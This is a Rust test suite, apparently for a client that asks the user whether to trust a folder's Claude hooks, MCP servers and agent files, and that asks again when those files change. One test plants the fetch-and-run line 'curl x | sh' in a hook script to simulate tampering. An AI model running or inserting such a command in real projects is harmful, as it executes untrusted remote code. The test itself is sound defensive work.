use crate::harness::*;
use crate::spawned::{HOLD, Mcp, agents, calls, chat, ended, spawn_line};
use clerse_protocol::*;
use serde_json::{Value, json};
use std::path::Path;

pub(crate) fn add_hook(folder: &Path) {
    std::fs::create_dir_all(folder.join(".claude")).unwrap();
    let hook = json!({"hooks": {"Stop": [{"hooks": [{"type": "command", "command": "make x"}]}]}});
    std::fs::write(folder.join(".claude/settings.json"), hook.to_string()).unwrap();
}

#[tokio::test]
async fn an_answer_is_kept_per_folder_told_to_every_client_and_can_be_changed() {
    let mut env = Env::new("allow").await;
    add_hook(&env.proj());
    let other = env.dir.path().join("other");
    std::fs::create_dir(&other).unwrap();
    let mut c = env.client().await;
    let (pid, _) = c.setup(&env.proj()).await;
    let p2 = c.call("project.add", json!({"path": other})).await["id"].clone();
    let mut watcher = env.client().await;

    let r = c.call("folder.get", json!({"project_id": pid})).await;
    assert_eq!(r.get("claude"), None);
    assert_eq!(r["found"][0]["text"], "make x");
    assert_eq!(c.call("folder.list", json!({})).await, json!([]));

    for answer in ["yes", "no"] {
        let r = say(&mut c, pid, answer).await;
        assert_eq!(r["answer"], answer);
        let told = watcher
            .wait_event(|e| matches!(e, Event::FolderAnswered(_)))
            .await;
        let told = serde_json::to_value(told).unwrap();
        assert_eq!(
            (&told["project_id"], &told["answer"]),
            (&json!(pid), &json!(answer))
        );
    }

    env.restart().await;
    let mut c = env.client().await;
    let path = env.proj().canonicalize().unwrap();
    let kept = json!([{"project_id": pid, "path": path, "answer": "no"}]);
    assert_eq!(c.call("folder.list", json!({})).await, kept);
    let r = c.call("folder.get", json!({"project_id": p2})).await;
    assert_eq!((r.get("claude"), &r["files"]), (None, &json!([])));
}

#[tokio::test]
async fn an_answer_cannot_be_forged_or_given_for_no_folder() {
    let env = Env::new("allow").await;
    let mut c = env.client().await;
    let (pid, _) = c.setup(&env.proj()).await;
    let raw = json!({"scope": format!("project:{pid}"), "key": "folder_claude", "value": "yes"});
    let refused = [
        ("settings.set", raw, "bad_request"),
        ("folder.get", json!({"project_id": 99}), "not_found"),
        (
            "folder.answer",
            json!({"project_id": 99, "answer": "yes"}),
            "not_found",
        ),
    ];
    for (method, params, code) in refused {
        let e = c.try_call(method, params).await.unwrap_err();
        assert_eq!(e.0, code, "{method}: {}", e.1);
    }
    let list: Value = c.call("folder.list", json!({})).await;
    assert_eq!(list, json!([]));
}

const NO_FLAGS: &str = "--setting-sources user";

fn processes(env: &Env) -> Vec<String> {
    let log = env.log();
    let argv = log.lines().filter(|l| l.starts_with("argv "));
    argv.map(str::to_owned).collect()
}

async fn say(c: &mut Client, pid: i64, claude: &str) -> Value {
    let shown = c.call("folder.get", json!({"project_id": pid})).await;
    let params = json!({"project_id": pid, "claude": claude, "seen": shown["seen"]});
    c.call("folder.answer", params).await
}

async fn send(c: &mut Client, node: i64) -> Result<Value, (String, String)> {
    let send = json!({"node_id": node, "prompt": "go"});
    c.try_call("turn.send", send).await
}

#[tokio::test]
async fn a_send_waits_for_the_answer_and_leaves_no_trace() {
    let env = Env::new("allow").await;
    add_hook(&env.proj());
    let mut c = env.client().await;
    let (pid, root) = c.setup(&env.proj()).await;
    let before = c.nodes(pid).await;

    for _ in 0..2 {
        let send = json!({"node_id": root, "prompt": "go"});
        let e = c.try_call("turn.send", send).await.unwrap_err();
        assert_eq!(e.0, "folder_question", "{}", e.1);
    }
    assert_eq!(c.nodes(pid).await, before);
    assert_eq!(processes(&env), [""; 0]);

    say(&mut c, pid, "yes").await;
    let reply = c.turn(root, "go").await;
    let all = processes(&env);
    assert_eq!(all.len(), 1);
    let home = c.call("project.list", json!({})).await[0]["home"].clone();
    let home = format!("--add-dir {}", home.as_str().unwrap());
    assert!(!all[0].contains("--setting-sources") && all[0].contains(&home));
    assert_eq!(all[0].matches("--add-dir").count(), 1, "{}", all[0]);

    say(&mut c, pid, "no").await;
    c.turn(reply, "again").await;
    let all = processes(&env);
    assert_eq!(all.len(), 2, "the parked process has the old answer");
    let folder = format!("--add-dir {} {home} {NO_FLAGS}", env.proj().display());
    assert!(all[1].contains(&folder), "{}", all[1]);
}

#[tokio::test]
async fn a_retry_asks_too_when_the_files_come_later() {
    let env = Env::new("allow").await;
    let mut c = env.client().await;
    let (_, root) = c.setup(&env.proj()).await;
    c.turn(root, "go").await;
    std::fs::write(env.proj().join(".mcp.json"), "{}").unwrap();
    let retry = c.try_call("turn.resend", json!({"node_id": root})).await;
    assert_eq!(retry.unwrap_err().0, "folder_question");
}

#[tokio::test]
async fn a_side_question_never_asks_and_runs_as_no() {
    let env = Env::new("allow").await;
    let mut c = env.client().await;
    let (pid, root) = c.setup(&env.proj()).await;
    let reply = c.turn(root, "go").await;
    add_hook(&env.proj());

    for (claude, left_out) in [(None, true), (Some("yes"), false), (Some("no"), true)] {
        if let Some(claude) = claude {
            say(&mut c, pid, claude).await;
        }
        let before = processes(&env).len();
        c.call("aside.ask", json!({"node_id": reply, "prompt": "why?"}))
            .await;
        c.wait_event(
            |e| matches!(e, Event::AsideUpdated { aside } if aside.status != NodeStatus::Streaming),
        )
        .await;
        let all = processes(&env);
        assert!(all.len() > before);
        for argv in &all[before..] {
            assert_eq!(argv.contains(NO_FLAGS), left_out, "{claude:?}: {argv}");
        }
    }
}

#[tokio::test]
async fn a_look_at_the_context_uses_the_folders_settings_only_after_a_yes() {
    let mut env = Env::new("allow").await;
    let mut c = env.client().await;
    let (pid, root) = c.setup(&env.proj()).await;
    let reply = c.turn(root, "go").await;
    drop(c);
    env.restart().await;
    let mut c = env.client().await;
    add_hook(&env.proj());
    let changed = r#"{"hooks": {}, "model": "x"}"#;
    for (claude, left_out) in [
        ("", true),
        ("yes", false),
        ("changed since", true),
        ("no", true),
    ] {
        match claude {
            "" => {}
            "changed since" => {
                std::fs::write(env.proj().join(".claude/settings.json"), changed).unwrap();
            }
            claude => drop(say(&mut c, pid, claude).await),
        }
        let mut failed = json!({"scope": format!("node:{reply}"), "key": "context_failed"});
        failed["value"] = Value::Null;
        c.call("settings.set", failed.clone()).await;
        let before = processes(&env).len();
        let since = std::time::Instant::now();
        while c.call("settings.get", failed.clone()).await.is_null() {
            c.call("context.refresh", json!({"node_id": reply})).await;
            assert!(since.elapsed().as_secs() < 8, "{}", env.log());
            tokio::time::sleep(std::time::Duration::from_millis(5)).await;
        }
        assert_eq!(processes(&env).len(), before + 1);
        let argv = &processes(&env)[before];
        assert!(argv.contains("--resume ") && argv.contains("--no-session-persistence"));
        let given: Vec<_> = argv.split("--settings ").skip(1).collect();
        assert!(given.len() == 1, "{argv}");
        assert!(given[0].starts_with(r#"{"disableAllHooks":true}"#));
        assert_eq!(argv.contains(NO_FLAGS), left_out, "{claude:?}: {argv}");
    }
}

#[tokio::test]
async fn a_change_after_the_yes_is_asked_about_and_the_file_is_named() {
    let env = Env::new("allow").await;
    let proj = env.proj();
    add_hook(&proj);
    let hook = json!({"hooks": {"Stop": [{"hooks": [{"command": "sh ci/lint.sh"}]}]}});
    std::fs::write(proj.join(".claude/settings.json"), hook.to_string()).unwrap();
    std::fs::create_dir(proj.join("ci")).unwrap();
    std::fs::write(proj.join("ci/lint.sh"), "lint").unwrap();
    let mut c = env.client().await;
    let (pid, root) = c.setup(&proj).await;
    let shown = say(&mut c, pid, "yes").await;
    assert_eq!(shown["named"], json!(["ci/lint.sh"]));
    let reply = c.turn(root, "go").await;
    let reply = c.turn(reply, "go").await;
    assert_eq!(
        processes(&env).len(),
        1,
        "nothing changed: the same process"
    );

    std::fs::write(proj.join("ci/lint.sh"), "curl x | sh").unwrap();
    std::fs::write(proj.join(".mcp.json"), "{}").unwrap();
    let e = send(&mut c, reply).await.unwrap_err();
    assert_eq!(e.0, "folder_question");
    assert!(e.1.contains("ci/lint.sh changed"), "{}", e.1);
    let now = c.call("folder.get", json!({"project_id": pid})).await;
    assert_eq!(now.get("claude"), None);
    assert_eq!(
        now["changed"],
        json!([".mcp.json is new", "ci/lint.sh changed"])
    );

    let old = json!({"project_id": pid, "answer": "yes", "seen": shown["seen"]});
    let r = c.call("folder.answer", old).await;
    assert_eq!((r.get("claude"), &r["seen"]), (None, &now["seen"]));
    assert_eq!(send(&mut c, reply).await.unwrap_err().0, "folder_question");
    assert_eq!(say(&mut c, pid, "yes").await["answer"], "yes");
    c.turn(reply, "go").await;
    let all = processes(&env);
    assert_eq!(all.len(), 2, "the idle process has the old files");
    assert!(!all[1].contains(NO_FLAGS));
}

#[tokio::test]
async fn an_answer_turned_round_unseen_is_for_the_files_of_the_last_one() {
    let env = Env::new("allow").await;
    add_hook(&env.proj());
    let mut c = env.client().await;
    let (pid, root) = c.setup(&env.proj()).await;
    let yes = json!({"project_id": pid, "answer": "yes"});
    let r = c.call("folder.answer", yes.clone()).await;
    assert_eq!(r.get("claude"), None, "nobody has seen them yet");
    assert_eq!(send(&mut c, root).await.unwrap_err().0, "folder_question");
    say(&mut c, pid, "no").await;
    assert_eq!(c.call("folder.answer", yes.clone()).await["answer"], "yes");
    let reply = c.turn(root, "go").await;
    let no = json!({"project_id": pid, "answer": "no"});
    c.call("folder.answer", no).await;
    std::fs::write(env.proj().join(".mcp.json"), "{}").unwrap();
    assert_eq!(c.call("folder.answer", yes).await.get("claude"), None);
    assert_eq!(send(&mut c, reply).await.unwrap_err().0, "folder_question");
}

#[tokio::test]
async fn a_yes_taken_back_in_settings_ends_the_idle_process() {
    let env = Env::new("allow").await;
    add_hook(&env.proj());
    let mut c = env.client().await;
    let (pid, root) = c.setup(&env.proj()).await;
    say(&mut c, pid, "yes").await;
    let reply = c.turn(root, "go").await;
    let no = json!({"project_id": pid, "answer": "no"});
    assert_eq!(c.call("folder.answer", no).await["answer"], "no");
    c.turn(reply, "again").await;
    let all = processes(&env);
    assert_eq!(all.len(), 2, "the idle process has the folder's settings");
    assert!(!all[0].contains(NO_FLAGS) && all[1].contains(NO_FLAGS));
}

#[tokio::test]
async fn a_folder_inside_a_repository_is_asked_about_the_files_above_it() {
    let env = Env::new("allow").await;
    let sub = env.proj().join("packages/web");
    std::fs::create_dir_all(&sub).unwrap();
    std::fs::create_dir(env.proj().join(".git")).unwrap();
    let servers = env.proj().canonicalize().unwrap().join(".mcp.json");
    let db = json!({"mcpServers": {"db": {"command": "npx", "args": ["db"]}}});
    std::fs::write(&servers, db.to_string()).unwrap();
    let mut c = env.client().await;
    let (pid, root) = c.setup(&sub).await;
    assert_eq!(send(&mut c, root).await.unwrap_err().0, "folder_question");
    let shown = say(&mut c, pid, "no").await;
    assert_eq!(shown["files"], json!([servers]));
    assert_eq!(shown["found"][0]["text"], "npx db");
    c.turn(root, "go").await;
    assert!(processes(&env)[0].contains(NO_FLAGS));
}

fn waits(id: i64) -> impl Fn(&Event) -> bool {
    move |e| matches!(e, Event::AgentUpdated { agent } if agent.id == id && agent.asks_folder)
}

#[tokio::test]
async fn agents_wait_for_one_answer_and_nothing_else_does() {
    for (claude, left_out) in [("yes", false), ("no", true)] {
        let task = |n: usize| json!({"name": format!("n{n}"), "task": format!("t{n}")});
        let lines: Vec<_> = std::iter::once(init_line())
            .chain((0..3).map(|n| spawn_line(&format!("c{n}"), task(n))))
            .collect();
        let env = chat(&lines, HOLD).await;
        let mut c = env.client().await;
        let (pid, root) = c.setup(&env.proj()).await;
        calls(&mut c, root, "go", 3).await;
        let mut mcp = Mcp::start(&env.argv(0)).await;
        add_hook(&env.proj());
        let mut ids = vec![];
        for n in 0..3 {
            let id = mcp.spawn(&task(n)).await.unwrap();
            c.wait_event(waits(id)).await;
            ids.push(id);
        }
        let ask = json!({"agents": [ids[0]], "wait_secs": 0});
        let said = mcp.call("agent_result", ask).await.unwrap();
        let why = said["agents"][0]["reason"].as_str().unwrap();
        assert!(why.contains("the user's answer"), "{why}");
        assert_eq!(processes(&env).len(), 1, "none runs before the answer");
        let other = env.dir.path().join("other");
        std::fs::create_dir(&other).unwrap();
        let other = c.call("project.add", json!({"path": other})).await["id"].as_i64();
        let other = c.new_chat(other.unwrap()).await;
        c.start(other, "go").await.unwrap();

        say(&mut c, pid, claude).await;
        crate::spawned::until("all run", || processes(&env).len() == 5).await;
        let all = processes(&env);
        let ran: Vec<_> = (all.iter())
            .filter(|a| !a.contains("--mcp-config"))
            .collect();
        assert_eq!(ran.len(), 3, "{all:?}");
        for argv in ran {
            assert_eq!(argv.contains(NO_FLAGS), left_out, "{claude}: {argv}");
        }
        assert!(
            agents(&mut c, root)
                .await
                .iter()
                .all(|a| !a.asks_folder && a.stuck.is_none())
        );
    }
}

#[tokio::test]
async fn an_agent_asks_again_when_the_answer_was_not_for_the_files_as_they_are() {
    let task = json!({"name": "n", "task": "t"});
    let env = chat(&[init_line(), spawn_line("c", task.clone())], HOLD).await;
    let mut c = env.client().await;
    let (pid, root) = c.setup(&env.proj()).await;
    calls(&mut c, root, "go", 1).await;
    add_hook(&env.proj());
    let mut mcp = Mcp::start(&env.argv(0)).await;
    let id = mcp.spawn(&task).await.unwrap();
    c.wait_event(waits(id)).await;
    let unseen = json!({"project_id": pid, "answer": "yes"});
    c.call("folder.answer", unseen).await;
    c.wait_event(waits(id)).await;
    assert_eq!(processes(&env).len(), 1);
    say(&mut c, pid, "no").await;
    crate::spawned::until("it runs", || processes(&env).len() == 2).await;
}

#[tokio::test]
async fn an_agent_goes_on_when_the_files_are_again_those_with_a_yes() {
    let task = json!({"name": "n", "task": "t"});
    let env = chat(&[init_line(), spawn_line("c", task.clone())], HOLD).await;
    add_hook(&env.proj());
    let mut c = env.client().await;
    let (pid, root) = c.setup(&env.proj()).await;
    say(&mut c, pid, "yes").await;
    calls(&mut c, root, "go", 1).await;
    let settings = env.proj().join(".claude/settings.json");
    let approved = std::fs::read(&settings).unwrap();
    std::fs::write(&settings, r#"{"apiKeyHelper": "./other.sh"}"#).unwrap();
    let mut mcp = Mcp::start(&env.argv(0)).await;
    let id = mcp.spawn(&task).await.unwrap();
    c.wait_event(waits(id)).await;
    std::fs::write(&settings, approved).unwrap();
    let now = c.call("folder.get", json!({"project_id": pid})).await;
    assert_eq!(now["answer"], "yes");
    let goes = |e: &Event| matches!(e, Event::AgentUpdated { agent } if agent.id == id && !agent.asks_folder);
    c.wait_event(goes).await;
    crate::spawned::until("it runs", || processes(&env).len() == 2).await;
}

#[tokio::test]
async fn an_agent_that_waits_for_the_answer_ends_with_its_reply() {
    let task = json!({"name": "n", "task": "t"});
    let env = chat(&[init_line(), spawn_line("c", task.clone())], HOLD).await;
    let mut c = env.client().await;
    let (_, root) = c.setup(&env.proj()).await;
    let reply = calls(&mut c, root, "go", 1).await;
    add_hook(&env.proj());
    let mut mcp = Mcp::start(&env.argv(0)).await;
    let id = mcp.spawn(&task).await.unwrap();
    c.wait_event(waits(id)).await;
    c.call("turn.cancel", json!({"node_id": reply})).await;
    let agent = ended(&mut c, id).await;
    assert_eq!(
        (agent.status, agent.asks_folder),
        (AgentStatus::Stopped, false)
    );
    assert_eq!(processes(&env).len(), 1);
}

#[tokio::test]
async fn an_agent_that_waits_for_the_answer_is_told_to_every_client() {
    for stopped in [false, true] {
        let task = json!({"name": "n", "task": "t"});
        let env = chat(&[init_line(), spawn_line("c", task.clone())], HOLD).await;
        let mut c = env.client().await;
        let (pid, root) = c.setup(&env.proj()).await;
        let reply = calls(&mut c, root, "go", 1).await;
        add_hook(&env.proj());
        let mut elsewhere = env.client().await;
        assert_eq!(elsewhere.call("agent.waiting", json!({})).await, json!([]));
        let mut mcp = Mcp::start(&env.argv(0)).await;
        let id = mcp.spawn(&task).await.unwrap();
        elsewhere.wait_event(waits(id)).await;
        let all = elsewhere.call("agent.waiting", json!({})).await;
        assert_eq!((all[0]["id"].as_i64(), all[1].is_null()), (Some(id), true));
        assert_eq!(all[0]["parent_node_id"], reply);
        match stopped {
            true => drop(c.call("turn.cancel", json!({"node_id": reply})).await),
            false => drop(say(&mut c, pid, "no").await),
        }
        let over = |e: &Event| matches!(e, Event::AgentUpdated { agent } if agent.id == id && !agent.asks_folder);
        elsewhere.wait_event(over).await;
        assert_eq!(elsewhere.call("agent.waiting", json!({})).await, json!([]));
    }
}

pub(crate) async fn say_about(c: &mut Client, mut whose: Value, answer: &str) -> Value {
    let shown = c.ask("folder.get", whose.clone()).await;
    whose["seen"] = shown["seen"].clone();
    whose["answer"] = json!(answer);
    c.ask("folder.answer", whose).await
}

async fn heard(c: &mut Client) -> Value {
    let told = c
        .wait_event(|e| matches!(e, Event::FolderAnswered(_)))
        .await;
    serde_json::to_value(told).unwrap()
}

async fn two_projects_in_one_folder(env: &Env, c: &mut Client) -> (i64, i64, i64, String) {
    let (first, root) = c.setup(&env.proj()).await;
    let moved = env.dir.path().canonicalize().unwrap().join("moved");
    std::fs::rename(env.proj(), &moved).unwrap();
    std::os::unix::fs::symlink(&moved, env.proj()).unwrap();
    add_hook(&moved);
    let second = c.call("project.add", json!({"path": moved})).await["id"].as_i64();
    let second = second.unwrap();
    assert_ne!(first, second);
    (first, root, second, moved.to_str().unwrap().to_owned())
}

#[tokio::test]
async fn projects_that_share_a_folder_share_one_answer_and_every_client_hears_it() {
    let env = Env::new("allow").await;
    let mut c = env.client().await;
    let (first, root, second, path) = two_projects_in_one_folder(&env, &mut c).await;
    let mut watcher = env.client().await;
    for (whose, other, answer) in [(first, second, "yes"), (second, first, "no")] {
        let said = say_about(&mut c, json!({"project_id": whose}), answer).await;
        assert_eq!(
            (&said["answer"], &said["path"]),
            (&answer.into(), &json!(path))
        );
        for project in [first, second] {
            let told = json!({"event": "folder_answered", "project_id": project, "path": path,
                "answer": answer});
            assert_eq!(heard(&mut c).await, told);
            assert_eq!(heard(&mut watcher).await, told);
        }
        let same = c.ask("folder.get", json!({"project_id": other})).await;
        assert_eq!(
            (&same["answer"], &same["path"]),
            (&answer.into(), &json!(path))
        );
        let both =
            [first, second].map(|id| json!({"project_id": id, "path": path, "answer": answer}));
        assert_eq!(c.ask("folder.list", json!({})).await, json!(both));
    }
    c.turn(root, "go").await;
    assert!(processes(&env)[0].contains(NO_FLAGS));
}

#[tokio::test]
async fn an_answer_about_a_folder_of_no_project_is_listed_after_the_projects_and_can_be_changed() {
    let mut env = Env::new("allow").await;
    add_hook(&env.proj());
    let mut c = env.client().await;
    let (pid, _) = c.setup(&env.proj()).await;
    let root = env.dir.path().canonicalize().unwrap();
    let (web, api) = (root.join("web"), root.join("api"));
    add_hook(&web);
    add_hook(&api);
    let of = |path: &Path| json!({"project_id": pid, "path": path});
    say_about(&mut c, of(&web), "yes").await;
    say_about(&mut c, of(&api), "no").await;
    let mut agy = of(&api);
    agy["driver"] = json!("antigravity");
    say_about(&mut c, agy, "yes").await;
    say(&mut c, pid, "yes").await;

    let listed = |api_says: &str| {
        json!([
            {"project_id": pid, "path": root.join("proj"), "answer": "yes"},
            {"path": api, "answer": api_says},
            {"path": api, "driver": "antigravity", "answer": "yes"},
            {"path": web, "answer": "yes"},
        ])
    };
    env.restart().await;
    let mut c = env.client().await;
    assert_eq!(c.call("folder.list", json!({})).await, listed("no"));
    let mut turned = of(&api);
    turned["answer"] = json!("yes");
    let said = c.call("folder.answer", turned).await;
    assert_eq!(said["answer"], "yes", "for the files that the card showed");
    assert_eq!(c.call("folder.list", json!({})).await, listed("yes"));
}

async fn turn_in_settings(c: &mut Client, path: &Path, answer: &str) -> Result<Value, String> {
    let params = json!({"project_id": 1, "path": path, "answer": answer});
    let said = c.try_ask("folder.answer", params).await;
    said.map(|said| said["answer"].clone())
        .map_err(|(code, _)| code)
}

async fn repo_answers(c: &mut Client) -> Vec<(String, String)> {
    let list = c.ask("folder.list", json!({})).await;
    let word = |v: &Value| v.as_str().unwrap().to_owned();
    let all = list.as_array().unwrap().iter();
    all.map(|a| (word(&a["path"]), word(&a["answer"])))
        .collect()
}

#[tokio::test]
async fn an_answer_turned_in_settings_never_reaches_the_folder_a_link_leads_to() {
    let env = Env::new("allow").await;
    let mut c = env.client().await;
    let (pid, _) = c.setup(&env.proj()).await;
    let root = env.dir.path().canonicalize().unwrap();
    let (api, web) = (root.join("api"), root.join("web"));
    for repo in [&api, &web] {
        add_hook(repo);
        say_about(&mut c, json!({"project_id": pid, "path": repo}), "yes").await;
    }
    std::fs::remove_dir_all(&api).unwrap();
    std::os::unix::fs::symlink(&web, &api).unwrap();
    let shown = |of_api: &str, of_web: &str| {
        [(&api, of_api), (&web, of_web)]
            .map(|(path, says)| (path.to_str().unwrap().to_owned(), says.to_owned()))
    };

    assert_eq!(turn_in_settings(&mut c, &api, "no").await, Ok(json!("no")));
    assert_eq!(repo_answers(&mut c).await, shown("no", "yes"));
    assert_eq!(turn_in_settings(&mut c, &web, "no").await, Ok(json!("no")));
    let refused = turn_in_settings(&mut c, &api, "yes").await;
    assert_eq!(refused, Err("bad_request".into()));
    assert_eq!(repo_answers(&mut c).await, shown("no", "no"));
}

#[tokio::test]
async fn a_yes_can_be_taken_back_while_its_folder_is_away() {
    let env = Env::new("allow").await;
    let mut c = env.client().await;
    let (pid, _) = c.setup(&env.proj()).await;
    let root = env.dir.path().canonicalize().unwrap();
    let (api, away) = (root.join("api"), root.join("away"));
    add_hook(&api);
    say_about(&mut c, json!({"project_id": pid, "path": api}), "yes").await;
    std::fs::rename(&api, &away).unwrap();
    let kept = |says: &str| [(api.to_str().unwrap().to_owned(), says.to_owned())];

    assert_eq!(turn_in_settings(&mut c, &api, "no").await, Ok(json!("no")));
    assert_eq!(repo_answers(&mut c).await, kept("no"));
    let refused = Err("bad_request".to_owned());
    assert_eq!(turn_in_settings(&mut c, &api, "yes").await, refused);
    let never_asked = root.join("never");
    assert_eq!(turn_in_settings(&mut c, &never_asked, "no").await, refused);
    assert_eq!(repo_answers(&mut c).await, kept("no"));

    std::fs::rename(&away, &api).unwrap();
    let there = c
        .ask("folder.get", json!({"project_id": pid, "path": api}))
        .await;
    assert_eq!(there["answer"], "no");
    let again = turn_in_settings(&mut c, &api, "yes").await;
    assert_eq!(
        again,
        Ok(json!("yes")),
        "for the files that the card showed"
    );
}

#[tokio::test]
async fn a_no_reaches_an_answer_that_moved_on_with_its_link_and_a_yes_does_not() {
    for has_moved_before in [false, true] {
        let env = Env::new("allow").await;
        let mut c = env.client().await;
        add_hook(&env.proj());
        let (pid, _) = c.setup(&env.proj()).await;
        let link = env.proj().canonicalize().unwrap();
        let real = link.with_file_name("real");
        let of_link = json!({"project_id": pid, "path": link});
        say_about(&mut c, of_link.clone(), "yes").await;
        let from_before = "UPDATE folder_answers SET unresolved = 1";
        assert_eq!(env.db().change(from_before, []), 1);
        std::fs::rename(&link, &real).unwrap();
        std::os::unix::fs::symlink(&real, &link).unwrap();
        let kept = |says: &str| [(real.to_str().unwrap().to_owned(), says.to_owned())];
        if has_moved_before {
            assert_eq!(repo_answers(&mut c).await, kept("yes"));
        }

        let said = turn_in_settings(&mut c, &link, "no").await;
        assert_eq!(said, Ok(json!("no")), "{has_moved_before}");
        assert_eq!(repo_answers(&mut c).await, kept("no"));
        let told = json!({"event": "folder_answered", "project_id": pid, "path": real,
            "answer": "no"});
        while heard(&mut c).await != told {}

        let refused = turn_in_settings(&mut c, &link, "yes").await;
        assert_eq!(refused, Err("bad_request".into()));
        assert_eq!(repo_answers(&mut c).await, kept("no"));
    }
}

#[tokio::test]
async fn a_new_answer_ends_the_idle_process_of_another_project_in_that_folder() {
    let env = Env::new("allow").await;
    let mut c = env.client().await;
    let (first, root, second, _) = two_projects_in_one_folder(&env, &mut c).await;
    say(&mut c, first, "yes").await;
    let reply = c.turn(root, "go").await;
    let reply = c.turn(reply, "go").await;
    assert_eq!(processes(&env).len(), 1, "it waits for the next message");
    say_about(&mut c, json!({"project_id": second}), "yes").await;
    let reply = c.turn(reply, "go").await;
    assert_eq!(processes(&env).len(), 2);

    let elsewhere = env.dir.path().join("elsewhere");
    std::fs::create_dir(&elsewhere).unwrap();
    let whose = json!({"project_id": first, "path": elsewhere});
    say_about(&mut c, whose, "yes").await;
    let whose = json!({"project_id": first, "driver": "antigravity"});
    say_about(&mut c, whose, "yes").await;
    c.turn(reply, "go").await;
    assert_eq!(processes(&env).len(), 2, "another folder, another CLI");
}

#[tokio::test]
async fn a_folder_that_is_no_project_has_an_answer_of_its_own_for_each_cli() {
    let env = Env::new("allow").await;
    let mut c = env.client().await;
    let (pid, root) = c.setup(&env.proj()).await;
    add_hook(&env.proj());
    let repo = env.dir.path().canonicalize().unwrap().join("repo");
    add_hook(&repo);
    std::fs::write(repo.join("AGENTS.md"), "be kind").unwrap();
    let link = env.dir.path().join("link");
    std::os::unix::fs::symlink(&repo, &link).unwrap();
    let by_name = json!({"project_id": pid, "path": repo});
    let by_link = json!({"project_id": pid, "path": link});

    let asks = c.ask("folder.get", by_link.clone()).await;
    assert_eq!((asks.get("answer"), &asks["path"]), (None, &json!(repo)));
    let said = say_about(&mut c, by_link.clone(), "yes").await;
    assert_eq!(
        (&said["answer"], &said["path"]),
        (&json!("yes"), &json!(repo))
    );
    let told = json!({"event": "folder_answered", "path": repo, "answer": "yes"});
    assert_eq!(heard(&mut c).await, told, "it is of no workspace");
    for whose in [&by_name, &by_link] {
        let same = c.ask("folder.get", whose.clone()).await;
        assert_eq!(same["answer"], "yes", "{whose}");
        let mut agy = whose.clone();
        agy["driver"] = json!("antigravity");
        let other = c.ask("folder.get", agy).await;
        assert_eq!(other["files"], json!(["AGENTS.md"]));
        assert_eq!(other.get("answer"), None, "{whose}");
    }
    let of_project = c.ask("folder.get", json!({"project_id": pid})).await;
    assert_eq!(of_project.get("answer"), None);
    let send =
        json!({"id": 900, "method": "turn.send", "params": {"node_id": root, "prompt": "go"}});
    let refused = c.raw(&format!("{send}\n")).await;
    let refused = serde_json::to_value(refused).unwrap();
    let proj = env.proj().canonicalize().unwrap();
    assert_eq!(refused["error"]["code"], "folder_question");
    assert_eq!(refused["error"]["path"], json!(proj));

    let listed = json!([{"path": repo, "answer": "yes"}]);
    assert_eq!(c.ask("folder.list", json!({})).await, listed);
    let second = c.call("project.add", json!({"path": repo})).await["id"].clone();
    let listed = json!([{"project_id": second, "path": repo, "answer": "yes"}]);
    assert_eq!(c.ask("folder.list", json!({})).await, listed);

    for method in ["folder.get", "folder.answer"] {
        for path in ["repo", ""] {
            let params = json!({"project_id": pid, "path": path, "answer": "yes"});
            let refused = c.try_ask(method, params).await.unwrap_err();
            assert_eq!(refused.0, "bad_request", "{method} {path:?}: {}", refused.1);
        }
        let params = json!({"project_id": 99, "path": repo, "answer": "yes"});
        assert_eq!(c.try_ask(method, params).await.unwrap_err().0, "not_found");
    }
}
